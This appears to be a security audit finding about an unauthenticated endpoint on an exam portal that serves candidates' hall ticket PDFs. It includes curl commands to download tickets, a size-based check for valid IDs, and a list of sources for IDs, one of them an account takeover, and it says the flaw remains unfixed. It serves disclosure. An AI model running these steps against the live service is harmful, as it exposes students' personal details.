# F9 - Unauthenticated Hall Ticket PDF

**Severity:** HIGH  
**Status:** EXISTS  
**Date found:** 2026-10-22  
**Date rechecked:** 2026-12-23  

---

## What It Is

`GET /hallticket/<id>/` returns a candidate's hall ticket PDF with no authentication at all:
- No session cookie
- No Authorization header
- No CSRF token
- No rate limit

The only protection is the hall ticket ID in the URL, which has good entropy (8 mutations → 404).

## Proof

```bash
curl https://beta.nptel.ac.in/hallticket/HT-XXXX-XXXX-XXXX/
→ 200 application/pdf 755,739 bytes
```

## Data in the PDF

| Field | Value |
|-------|-------|
| Name | <redacted> |
| DOB | <redacted-dob> |
| NOC Registration | NOC<redacted> |
| Course | CS163 Introduction to Algorithms and Analysis |
| Exam Date | Friday, 23 October 2026 |
| Centre | CORE TECHNOLOGIES |
| Venue | <redacted>, <redacted>, NH-16, Service Road, Near <redacted>, <redacted>, <redacted>, Andhra Pradesh, India, <pin> |

## How to Exploit

```bash
# Just GET - that's it
curl -O https://beta.nptel.ac.in/hallticket/HT-XXXX-XXXX-XXXX/
```

Valid hall ticket IDs are obtainable from:
1. F2b account takeover (steal the victim's data)
2. College Local Chapter circulars (published publicly)
3. Candidate sharing their own hall ticket
4. Shared drives, screenshots, social media

## IDOR Check

```bash
# Valid ID → 200, 755KB
curl -s -o /dev/null -w "%{size_download}" https://beta.nptel.ac.in/hallticket/HT-XXXX-XXXX-XXXX/
# → 755739

# Invalid IDs → 9 bytes
curl -s -o /dev/null -w "%{size_download}" https://beta.nptel.ac.in/hallticket/HT-AAAA-BBBB-CCCC/
# → 9
```

## Why It Wasn't Fixed

F2 was the headline vulnerability. F9 is a separate, independent bug that doesn't depend on auth at all. It was overlooked in the rush to fix the critical finding.

## Current Status

**EXISTS.** Same hall ticket ID from October 2026 still works in December 2026. Untouched.

## Related Findings

- **f10-persistence/** - The same ID is still accessible
- **f2-email-verified-gate/** - Was used to discover IDs (but F9 works independently)
